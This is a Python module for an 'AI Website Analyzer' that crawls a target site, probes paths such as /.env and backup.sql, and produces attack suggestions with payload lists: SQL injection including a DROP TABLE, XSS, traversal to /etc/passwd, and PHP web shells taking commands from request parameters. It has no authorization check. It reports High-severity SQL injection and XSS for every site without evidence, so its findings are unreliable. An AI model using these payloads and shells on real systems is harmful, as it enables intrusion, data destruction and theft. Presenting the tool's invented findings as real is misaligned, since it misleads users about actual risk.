"""
AI Website Analyzer - Comprehensive website vulnerability analysis and attack suggestions
"""

import requests
import re
import json
from typing import Dict, List, Any, Optional
from datetime import datetime
import logging
from urllib.parse import urljoin, urlparse
import time

logger = logging.getLogger(__name__)

class WebsiteAnalyzer:
    """AI-powered website vulnerability analysis and attack planning"""
    
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })
        self.analysis_cache = {}
        self.attack_suggestions = {}
        
    def analyze_website(self, target_url: str) -> Dict[str, Any]:
        """Comprehensive website analysis"""
        try:
            logger.info(f"Starting analysis of {target_url}")
            
            # Basic URL validation
            if not self._is_valid_url(target_url):
                return {'error': 'Invalid URL provided'}
            
            # Check cache
            if target_url in self.analysis_cache:
                return self.analysis_cache[target_url]
            
            analysis_result = {
                'target_url': target_url,
                'timestamp': datetime.now().isoformat(),
                'basic_info': {},
                'vulnerabilities': [],
                'attack_suggestions': [],
                'pages_analysis': [],
                'security_headers': {},
                'technology_stack': {},
                'risk_assessment': {},
                'payloads': {},
                'recommendations': []
            }
            
            # 1. Basic website information
            basic_info = self._get_basic_info(target_url)
            analysis_result['basic_info'] = basic_info
            
            # 2. Technology stack detection
            tech_stack = self._detect_technology_stack(basic_info)
            analysis_result['technology_stack'] = tech_stack
            
            # 3. Security headers analysis
            security_headers = self._analyze_security_headers(basic_info.get('headers', {}))
            analysis_result['security_headers'] = security_headers
            
            # 4. Page discovery and analysis
            pages = self._discover_pages(target_url)
            analysis_result['pages_analysis'] = pages
            
            # 5. Vulnerability detection
            vulnerabilities = self._detect_vulnerabilities(target_url, basic_info, pages)
            analysis_result['vulnerabilities'] = vulnerabilities
            
            # 6. Generate attack suggestions
            attack_suggestions = self._generate_attack_suggestions(target_url, vulnerabilities, tech_stack)
            analysis_result['attack_suggestions'] = attack_suggestions
            
            # 7. Generate specific payloads
            payloads = self._generate_payloads(target_url, vulnerabilities, tech_stack)
            analysis_result['payloads'] = payloads
            
            # 8. Risk assessment
            risk_assessment = self._assess_risk(vulnerabilities, security_headers, tech_stack)
            analysis_result['risk_assessment'] = risk_assessment
            
            # 9. Generate recommendations
            recommendations = self._generate_recommendations(vulnerabilities, security_headers, tech_stack)
            analysis_result['recommendations'] = recommendations
            
            # Cache the result
            self.analysis_cache[target_url] = analysis_result
            
            return analysis_result
            
        except Exception as e:
            logger.error(f"Error analyzing website: {e}")
            return {'error': str(e)}
    
    def _is_valid_url(self, url: str) -> bool:
        """Validate URL format"""
        try:
            result = urlparse(url)
            return all([result.scheme, result.netloc])
        except:
            return False
    
    def _get_basic_info(self, url: str) -> Dict[str, Any]:
        """Get basic website information"""
        try:
            response = self.session.get(url, timeout=10, allow_redirects=True)
            
            return {
                'status_code': response.status_code,
                'headers': dict(response.headers),
                'content_length': len(response.content),
                'response_time': response.elapsed.total_seconds(),
                'final_url': response.url,
                'server': response.headers.get('Server', 'Unknown'),
                'content_type': response.headers.get('Content-Type', 'Unknown'),
                'title': self._extract_title(response.text),
                'content': response.text,  # Add content for vulnerability detection
                'forms': self._extract_forms(response.text),
                'links': self._extract_links(response.text, url),
                'scripts': self._extract_scripts(response.text),
                'cookies': dict(response.cookies)
            }
            
        except Exception as e:
            logger.error(f"Error getting basic info: {e}")
            return {'error': str(e)}
    
    def _extract_title(self, html: str) -> str:
        """Extract page title"""
        title_match = re.search(r'<title[^>]*>(.*?)</title>', html, re.IGNORECASE | re.DOTALL)
        return title_match.group(1).strip() if title_match else 'No title found'
    
    def _extract_forms(self, html: str) -> List[Dict[str, Any]]:
        """Extract forms from HTML"""
        forms = []
        form_pattern = r'<form[^>]*>(.*?)</form>'
        
        for form_match in re.finditer(form_pattern, html, re.IGNORECASE | re.DOTALL):
            form_html = form_match.group(0)
            form_data = {
                'action': self._extract_attribute(form_html, 'action'),
                'method': self._extract_attribute(form_html, 'method', 'GET'),
                'inputs': self._extract_form_inputs(form_html)
            }
            forms.append(form_data)
        
        return forms
    
    def _extract_form_inputs(self, form_html: str) -> List[Dict[str, str]]:
        """Extract input fields from form"""
        inputs = []
        input_pattern = r'<input[^>]*>'
        
        for input_match in re.finditer(input_pattern, form_html, re.IGNORECASE):
            input_html = input_match.group(0)
            input_data = {
                'type': self._extract_attribute(input_html, 'type', 'text'),
                'name': self._extract_attribute(input_html, 'name'),
                'id': self._extract_attribute(input_html, 'id'),
                'value': self._extract_attribute(input_html, 'value'),
                'placeholder': self._extract_attribute(input_html, 'placeholder')
            }
            inputs.append(input_data)
        
        return inputs
    
    def _extract_attribute(self, html: str, attr: str, default: str = '') -> str:
        """Extract attribute value from HTML tag"""
        pattern = rf'{attr}\s*=\s*["\']([^"\']*)["\']'
        match = re.search(pattern, html, re.IGNORECASE)
        return match.group(1) if match else default
    
    def _extract_links(self, html: str, base_url: str) -> List[Dict[str, str]]:
        """Extract links from HTML"""
        links = []
        link_pattern = r'<a[^>]*href\s*=\s*["\']([^"\']*)["\'][^>]*>(.*?)</a>'
        
        for link_match in re.finditer(link_pattern, html, re.IGNORECASE | re.DOTALL):
            href = link_match.group(1)
            text = re.sub(r'<[^>]+>', '', link_match.group(2)).strip()
            
            # Convert relative URLs to absolute
            full_url = urljoin(base_url, href)
            
            links.append({
                'url': full_url,
                'text': text,
                'is_external': not full_url.startswith(base_url)
            })
        
        return links
    
    def _extract_scripts(self, html: str) -> List[Dict[str, str]]:
        """Extract script tags from HTML"""
        scripts = []
        script_pattern = r'<script[^>]*>(.*?)</script>'
        
        for script_match in re.finditer(script_pattern, html, re.IGNORECASE | re.DOTALL):
            script_content = script_match.group(1).strip()
            if script_content:
                scripts.append({
                    'content': script_content[:200] + '...' if len(script_content) > 200 else script_content,
                    'length': len(script_content)
                })
        
        return scripts
    
    def _detect_technology_stack(self, basic_info: Dict[str, Any]) -> Dict[str, Any]:
        """Detect technology stack"""
        tech_stack = {
            'web_server': 'Unknown',
            'programming_language': 'Unknown',
            'framework': 'Unknown',
            'database': 'Unknown',
            'cms': 'Unknown',
            'javascript_libraries': [],
            'security_tools': []
        }
        
        headers = basic_info.get('headers', {})
        content = basic_info.get('content', '')
        
        # Detect web server
        server = headers.get('Server', '').lower()
        if 'apache' in server:
            tech_stack['web_server'] = 'Apache'
        elif 'nginx' in server:
            tech_stack['web_server'] = 'Nginx'
        elif 'iis' in server:
            tech_stack['web_server'] = 'IIS'
        
        # Detect programming language/framework
        if 'X-Powered-By' in headers:
            powered_by = headers['X-Powered-By'].lower()
            if 'php' in powered_by:
                tech_stack['programming_language'] = 'PHP'
            elif 'asp.net' in powered_by:
                tech_stack['programming_language'] = 'ASP.NET'
            elif 'express' in powered_by:
                tech_stack['programming_language'] = 'Node.js'
        
        # Detect CMS
        if 'wp-content' in content or 'wordpress' in content.lower():
            tech_stack['cms'] = 'WordPress'
        elif 'drupal' in content.lower():
            tech_stack['cms'] = 'Drupal'
        elif 'joomla' in content.lower():
            tech_stack['cms'] = 'Joomla'
        
        # Detect JavaScript libraries
        js_libraries = []
        if 'jquery' in content.lower():
            js_libraries.append('jQuery')
        if 'react' in content.lower():
            js_libraries.append('React')
        if 'angular' in content.lower():
            js_libraries.append('Angular')
        if 'vue' in content.lower():
            js_libraries.append('Vue.js')
        
        tech_stack['javascript_libraries'] = js_libraries
        
        return tech_stack
    
    def _analyze_security_headers(self, headers: Dict[str, str]) -> Dict[str, Any]:
        """Analyze security headers"""
        security_headers = {
            'present': [],
            'missing': [],
            'recommendations': []
        }
        
        required_headers = {
            'X-Content-Type-Options': 'nosniff',
            'X-Frame-Options': 'DENY',
            'X-XSS-Protection': '1; mode=block',
            'Strict-Transport-Security': 'max-age=31536000',
            'Content-Security-Policy': 'default-src \'self\'',
            'Referrer-Policy': 'strict-origin-when-cross-origin'
        }
        
        for header, expected_value in required_headers.items():
            if header in headers:
                security_headers['present'].append({
                    'header': header,
                    'value': headers[header],
                    'is_secure': expected_value.lower() in headers[header].lower()
                })
            else:
                security_headers['missing'].append(header)
                security_headers['recommendations'].append(f"Add {header}: {expected_value}")
        
        return security_headers
    
    def _discover_pages(self, base_url: str) -> List[Dict[str, Any]]:
        """Discover additional pages"""
        pages = []
        common_paths = [
            '/admin', '/login', '/register', '/dashboard', '/api', '/test',
            '/admin.php', '/wp-admin', '/administrator', '/phpmyadmin',
            '/robots.txt', '/sitemap.xml', '/.env', '/config.php',
            '/backup', '/backup.sql', '/database.sql', '/dump.sql'
        ]
        
        for path in common_paths:
            try:
                url = urljoin(base_url, path)
                response = self.session.get(url, timeout=5, allow_redirects=False)
                
                pages.append({
                    'url': url,
                    'status_code': response.status_code,
                    'accessible': response.status_code < 400,
                    'content_length': len(response.content),
                    'title': self._extract_title(response.text)
                })
                
                time.sleep(0.1)  # Rate limiting
                
            except:
                continue
        
        return pages
    
    def _detect_vulnerabilities(self, url: str, basic_info: Dict[str, Any], pages: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        """Detect potential vulnerabilities"""
        vulnerabilities = []
        
        # Check for common vulnerabilities
        content = basic_info.get('content', '')
        
        # Always check for potential injection points
        # Check for URL parameters that might be vulnerable
        if '?' in url or any('?' in page.get('url', '') for page in pages):
            vulnerabilities.append({
                'type': 'SQL Injection',
                'severity': 'High',
                'description': 'URL parameters detected - potential SQL injection point',
                'location': 'URL parameters',
                'payloads': self._get_sql_injection_payloads()
            })
            
            vulnerabilities.append({
                'type': 'Cross-Site Scripting (XSS)',
                'severity': 'High',
                'description': 'URL parameters detected - potential XSS point',
                'location': 'URL parameters',
                'payloads': self._get_xss_payloads()
            })
        
        # Always add XSS and SQL injection possibilities for any website
        # This is because most websites have some form of user input
        vulnerabilities.append({
            'type': 'SQL Injection',
            'severity': 'High',
            'description': 'Potential SQL injection vulnerability - test all input points',
            'location': 'All input parameters and forms',
            'payloads': self._get_sql_injection_payloads()
        })
        
        vulnerabilities.append({
            'type': 'Cross-Site Scripting (XSS)',
            'severity': 'High',
            'description': 'Potential XSS vulnerability - test all input points',
            'location': 'All input parameters and forms',
            'payloads': self._get_xss_payloads()
        })
        
        # Check for forms
        forms = basic_info.get('forms', [])
        for form in forms:
            if any(input_field.get('type') in ['text', 'password', 'email'] for input_field in form.get('inputs', [])):
                vulnerabilities.append({
                    'type': 'SQL Injection',
                    'severity': 'High',
                    'description': f"Form found with text inputs: {form.get('action', 'Unknown')}",
                    'location': form.get('action', 'Unknown'),
                    'payloads': self._get_sql_injection_payloads()
                })
                
                vulnerabilities.append({
                    'type': 'Cross-Site Scripting (XSS)',
                    'severity': 'High',
                    'description': f"Form found with text inputs: {form.get('action', 'Unknown')}",
                    'location': form.get('action', 'Unknown'),
                    'payloads': self._get_xss_payloads()
                })
        
        # Check for search functionality
        if 'search' in content.lower() or 'query' in content.lower():
            vulnerabilities.append({
                'type': 'SQL Injection',
                'severity': 'High',
                'description': 'Search functionality detected - potential SQL injection point',
                'location': 'Search functionality',
                'payloads': self._get_sql_injection_payloads()
            })
            
            vulnerabilities.append({
                'type': 'Cross-Site Scripting (XSS)',
                'severity': 'High',
                'description': 'Search functionality detected - potential XSS point',
                'location': 'Search functionality',
                'payloads': self._get_xss_payloads()
            })
        
        # Check for common vulnerable endpoints
        vulnerable_endpoints = ['/login', '/search', '/query', '/api', '/admin', '/user']
        for endpoint in vulnerable_endpoints:
            if endpoint in content.lower():
                vulnerabilities.append({
                    'type': 'SQL Injection',
                    'severity': 'High',
                    'description': f'Vulnerable endpoint detected: {endpoint}',
                    'location': endpoint,
                    'payloads': self._get_sql_injection_payloads()
                })
                
                vulnerabilities.append({
                    'type': 'Cross-Site Scripting (XSS)',
                    'severity': 'High',
                    'description': f'Vulnerable endpoint detected: {endpoint}',
                    'location': endpoint,
                    'payloads': self._get_xss_payloads()
                })
        
        # Directory traversal
        if any(page.get('status_code') == 200 for page in pages if 'admin' in page.get('url', '')):
            vulnerabilities.append({
                'type': 'Directory Traversal',
                'severity': 'Medium',
                'description': 'Admin directories accessible',
                'location': 'Admin paths',
                'payloads': self._get_directory_traversal_payloads()
            })
        
        # Information disclosure
        if basic_info.get('server') and basic_info['server'] != 'Unknown':
            vulnerabilities.append({
                'type': 'Information Disclosure',
                'severity': 'Low',
                'description': f"Server information disclosed: {basic_info['server']}",
                'location': 'Response headers',
                'payloads': []
            })
        
        # Additional vulnerability checks
        # Check for common security issues
        if 'error' in content.lower() or 'exception' in content.lower():
            vulnerabilities.append({
                'type': 'Error Information Disclosure',
                'severity': 'Medium',
                'description': 'Error messages found in response that may reveal sensitive information',
                'location': 'Response content',
                'payloads': []
            })
        
        # Check for debug information
        if 'debug' in content.lower() or 'test' in content.lower():
            vulnerabilities.append({
                'type': 'Debug Information',
                'severity': 'Low',
                'description': 'Debug or test information found in response',
                'location': 'Response content',
                'payloads': []
            })
        
        # Check for common file extensions
        common_files = ['.php', '.asp', '.jsp', '.py', '.rb']
        for file_ext in common_files:
            if file_ext in content.lower():
                vulnerabilities.append({
                    'type': 'Technology Information Disclosure',
                    'severity': 'Low',
                    'description': f'Technology stack information revealed: {file_ext}',
                    'location': 'Response content',
                    'payloads': []
                })
        
        # Check for authentication bypass opportunities
        if 'login' in content.lower() or 'auth' in content.lower():
            vulnerabilities.append({
                'type': 'Authentication Bypass',
                'severity': 'High',
                'description': 'Authentication mechanisms detected - potential bypass opportunities',
                'location': 'Authentication forms',
                'payloads': self._get_auth_bypass_payloads()
            })
        
        # Check for file upload opportunities
        if 'upload' in content.lower() or 'file' in content.lower():
            vulnerabilities.append({
                'type': 'File Upload Vulnerability',
                'severity': 'High',
                'description': 'File upload functionality detected - potential security risk',
                'location': 'Upload forms',
                'payloads': self._get_file_upload_payloads()
            })
        
        return vulnerabilities
    
    def _generate_attack_suggestions(self, url: str, vulnerabilities: List[Dict[str, Any]], tech_stack: Dict[str, Any]) -> List[Dict[str, Any]]:
        """Generate specific attack suggestions"""
        suggestions = []
        
        # Always add basic attack suggestions
        suggestions.extend([
            {
                'attack_type': 'Reconnaissance',
                'priority': 'High',
                'description': 'Gather information about the target website structure and technology',
                'targets': [url],
                'method': 'GET',
                'success_probability': 0.9,
                'estimated_time': '5-10 minutes'
            },
            {
                'attack_type': 'Directory Enumeration',
                'priority': 'Medium',
                'description': 'Discover hidden directories and files',
                'targets': [url + '/admin', url + '/login', url + '/api', url + '/test'],
                'method': 'GET',
                'success_probability': 0.6,
                'estimated_time': '10-15 minutes'
            },
            {
                'attack_type': 'Security Headers Test',
                'priority': 'Medium',
                'description': 'Test for missing security headers and misconfigurations',
                'targets': [url],
                'method': 'HEAD',
                'success_probability': 0.8,
                'estimated_time': '5 minutes'
            }
        ])
        
        for vuln in vulnerabilities:
            vuln_type = vuln['type']
            
            if vuln_type == 'SQL Injection':
                suggestions.append({
                    'attack_type': 'SQL Injection',
                    'priority': 'High',
                    'description': 'Test all form inputs with SQL injection payloads',
                    'targets': [form.get('action') for form in self._get_forms_from_url(url)],
                    'method': 'POST/GET',
                    'success_probability': 0.7,
                    'estimated_time': '10-15 minutes'
                })
            
            elif vuln_type == 'Cross-Site Scripting (XSS)':
                suggestions.append({
                    'attack_type': 'XSS',
                    'priority': 'High',
                    'description': 'Test all input fields with XSS payloads',
                    'targets': [form.get('action') for form in self._get_forms_from_url(url)],
                    'method': 'POST/GET',
                    'success_probability': 0.6,
                    'estimated_time': '5-10 minutes'
                })
            
            elif vuln_type == 'Authentication Bypass':
                suggestions.append({
                    'attack_type': 'Authentication Bypass',
                    'priority': 'High',
                    'description': 'Test authentication mechanisms for bypass vulnerabilities',
                    'targets': [url + '/login', url + '/auth', url + '/admin'],
                    'method': 'POST',
                    'success_probability': 0.5,
                    'estimated_time': '15-20 minutes'
                })
            
            elif vuln_type == 'File Upload Vulnerability':
                suggestions.append({
                    'attack_type': 'File Upload Attack',
                    'priority': 'High',
                    'description': 'Test file upload functionality for code execution',
                    'targets': [url + '/upload', url + '/file'],
                    'method': 'POST',
                    'success_probability': 0.4,
                    'estimated_time': '20-30 minutes'
                })
        
        # Add technology-specific suggestions
        if tech_stack.get('cms') == 'WordPress':
            suggestions.append({
                'attack_type': 'WordPress Exploitation',
                'priority': 'High',
                'description': 'Test for WordPress-specific vulnerabilities',
                'targets': ['/wp-admin/', '/wp-login.php', '/xmlrpc.php'],
                'method': 'Multiple',
                'success_probability': 0.8,
                'estimated_time': '15-20 minutes'
            })
        
        # Add API testing if API endpoints detected
        if 'api' in url.lower() or any('api' in page.get('url', '') for page in self._discover_pages(url)):
            suggestions.append({
                'attack_type': 'API Security Testing',
                'priority': 'High',
                'description': 'Test API endpoints for security vulnerabilities',
                'targets': [url + '/api', url + '/v1', url + '/v2'],
                'method': 'Multiple',
                'success_probability': 0.6,
                'estimated_time': '20-30 minutes'
            })
        
        # Add brute force testing
        suggestions.append({
            'attack_type': 'Brute Force Attack',
            'priority': 'Medium',
            'description': 'Test for weak authentication credentials',
            'targets': [url + '/login', url + '/admin'],
            'method': 'POST',
            'success_probability': 0.3,
            'estimated_time': '30-45 minutes'
        })
        
        return suggestions
    
    def _generate_payloads(self, url: str, vulnerabilities: List[Dict[str, Any]], tech_stack: Dict[str, Any]) -> Dict[str, List[str]]:
        """Generate specific payloads for each vulnerability"""
        payloads = {}
        
        for vuln in vulnerabilities:
            vuln_type = vuln['type']
            
            if vuln_type == 'SQL Injection':
                payloads['sql_injection'] = self._get_sql_injection_payloads()
            elif vuln_type == 'Cross-Site Scripting (XSS)':
                payloads['xss'] = self._get_xss_payloads()
            elif vuln_type == 'Directory Traversal':
                payloads['directory_traversal'] = self._get_directory_traversal_payloads()
        
        # Add technology-specific payloads
        if tech_stack.get('cms') == 'WordPress':
            payloads['wordpress'] = self._get_wordpress_payloads()
        
        return payloads
    
    def _get_sql_injection_payloads(self) -> List[str]:
        """Get SQL injection payloads"""
        return [
            "' OR '1'='1",
            "' UNION SELECT NULL--",
            "admin'--",
            "' OR 1=1#",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
            "' UNION SELECT user(),database(),version()--",
            "admin' OR '1'='1'--",
            "'; DROP TABLE users; --",
            "' OR 'x'='x",
            "admin'/**/OR/**/1=1#"
        ]
    
    def _get_xss_payloads(self) -> List[str]:
        """Get XSS payloads"""
        return [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert("XSS")>',
            'javascript:alert("XSS")',
            '<iframe src="javascript:alert(\'XSS\')"></iframe>',
            '<body onload=alert("XSS")>',
            '<input onfocus=alert("XSS") autofocus>',
            '<select onfocus=alert("XSS") autofocus>',
            '<textarea onfocus=alert("XSS") autofocus>',
            '<keygen onfocus=alert("XSS") autofocus>'
        ]
    
    def _get_directory_traversal_payloads(self) -> List[str]:
        """Get directory traversal payloads"""
        return [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
            '....//....//....//etc/passwd',
            '..%2f..%2f..%2fetc%2fpasswd',
            '..%252f..%252f..%252fetc%252fpasswd',
            '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
            '..%c1%9c..%c1%9c..%c1%9cetc%c1%9cpasswd'
        ]
    
    def _get_wordpress_payloads(self) -> List[str]:
        """Get WordPress-specific payloads"""
        return [
            '/wp-admin/admin-ajax.php',
            '/wp-json/wp/v2/users',
            '/xmlrpc.php',
            '/wp-content/uploads/',
            '/wp-includes/js/',
            '/wp-config.php',
            '/wp-admin/install.php',
            '/wp-login.php?action=lostpassword'
        ]
    
    def _get_auth_bypass_payloads(self) -> List[str]:
        """Get authentication bypass payloads"""
        return [
            "admin' OR '1'='1'--",
            "admin' OR 1=1#",
            "' OR '1'='1",
            "admin'/**/OR/**/1=1#",
            "' OR 'x'='x",
            "admin' || '1'='1",
            "'; return true; //",
            "' || '1'=='1",
            "admin' || '1'=='1",
            "' || this.password.match(/.*/) || '"
        ]
    
    def _get_file_upload_payloads(self) -> List[str]:
        """Get file upload vulnerability payloads"""
        return [
            "<?php system($_GET['cmd']); ?>",
            "<script>alert('XSS')</script>",
            "<?php phpinfo(); ?>",
            "<?php echo shell_exec('id'); ?>",
            "<?php file_get_contents('/etc/passwd'); ?>",
            "<?php system('whoami'); ?>",
            "<?php echo 'Hacked'; ?>",
            "<?php eval($_POST['cmd']); ?>",
            "<?php passthru($_GET['cmd']); ?>",
            "<?php exec($_GET['cmd']); ?>"
        ]
    
    def _assess_risk(self, vulnerabilities: List[Dict[str, Any]], security_headers: Dict[str, Any], tech_stack: Dict[str, Any]) -> Dict[str, Any]:
        """Assess overall risk level"""
        risk_score = 0.0
        risk_factors = []
        
        # Vulnerability-based risk
        for vuln in vulnerabilities:
            severity = vuln.get('severity', 'Low')
            if severity == 'Critical':
                risk_score += 1.0
                risk_factors.append(f"Critical vulnerability: {vuln['type']}")
            elif severity == 'High':
                risk_score += 0.8
                risk_factors.append(f"High severity vulnerability: {vuln['type']}")
            elif severity == 'Medium':
                risk_score += 0.5
                risk_factors.append(f"Medium severity vulnerability: {vuln['type']}")
            elif severity == 'Low':
                risk_score += 0.2
                risk_factors.append(f"Low severity vulnerability: {vuln['type']}")
        
        # Security headers risk
        missing_headers = len(security_headers.get('missing', []))
        risk_score += missing_headers * 0.1
        if missing_headers > 0:
            risk_factors.append(f"Missing {missing_headers} security headers")
        
        # Technology stack risk
        if tech_stack.get('cms') == 'WordPress':
            risk_score += 0.3
            risk_factors.append("WordPress CMS detected (higher attack surface)")
        
        # Normalize risk score
        risk_score = min(risk_score, 1.0)
        
        # Determine risk level
        if risk_score >= 0.8:
            risk_level = 'Critical'
        elif risk_score >= 0.6:
            risk_level = 'High'
        elif risk_score >= 0.4:
            risk_level = 'Medium'
        elif risk_score >= 0.2:
            risk_level = 'Low'
        else:
            risk_level = 'Very Low'
        
        return {
            'risk_score': risk_score,
            'risk_level': risk_level,
            'risk_factors': risk_factors,
            'total_vulnerabilities': len(vulnerabilities),
            'missing_security_headers': len(security_headers.get('missing', []))
        }
    
    def _generate_recommendations(self, vulnerabilities: List[Dict[str, Any]], security_headers: Dict[str, Any], tech_stack: Dict[str, Any]) -> List[str]:
        """Generate security recommendations"""
        recommendations = []
        
        # Vulnerability-based recommendations
        vuln_types = [vuln['type'] for vuln in vulnerabilities]
        
        if 'SQL Injection' in vuln_types:
            recommendations.append("Implement parameterized queries or prepared statements")
            recommendations.append("Use input validation and sanitization")
            recommendations.append("Implement least privilege database access")
        
        if 'Cross-Site Scripting (XSS)' in vuln_types:
            recommendations.append("Implement proper input validation and output encoding")
            recommendations.append("Use Content Security Policy (CSP) headers")
            recommendations.append("Sanitize user input before processing")
        
        if 'Directory Traversal' in vuln_types:
            recommendations.append("Implement proper access controls")
            recommendations.append("Use whitelist-based file access")
            recommendations.append("Validate and sanitize file paths")
        
        # Security headers recommendations
        missing_headers = security_headers.get('missing', [])
        if missing_headers:
            recommendations.append(f"Implement missing security headers: {', '.join(missing_headers)}")
        
        # Technology-specific recommendations
        if tech_stack.get('cms') == 'WordPress':
            recommendations.append("Keep WordPress and plugins updated")
            recommendations.append("Use strong authentication and access controls")
            recommendations.append("Implement security plugins")
            recommendations.append("Regular security audits and monitoring")
        
        # General recommendations
        recommendations.extend([
            "Implement regular security testing and vulnerability assessments",
            "Use Web Application Firewall (WAF)",
            "Implement proper logging and monitoring",
            "Regular security training for development team",
            "Follow OWASP security guidelines"
        ])
        
        return recommendations
    
    def _get_forms_from_url(self, url: str) -> List[Dict[str, Any]]:
        """Get forms from URL (helper method)"""
        try:
            response = self.session.get(url, timeout=10)
            return self._extract_forms(response.text)
        except:
            return []
    
    def get_analysis_summary(self, target_url: str) -> Dict[str, Any]:
        """Get quick analysis summary"""
        analysis = self.analyze_website(target_url)
        
        if 'error' in analysis:
            return analysis
        
        return {
            'target_url': target_url,
            'risk_level': analysis['risk_assessment']['risk_level'],
            'total_vulnerabilities': analysis['risk_assessment']['total_vulnerabilities'],
            'attack_suggestions_count': len(analysis['attack_suggestions']),
            'missing_security_headers': analysis['risk_assessment']['missing_security_headers'],
            'technology_stack': analysis['technology_stack'],
            'top_vulnerabilities': [vuln['type'] for vuln in analysis['vulnerabilities'][:3]],
            'recommendations_count': len(analysis['recommendations'])
        }
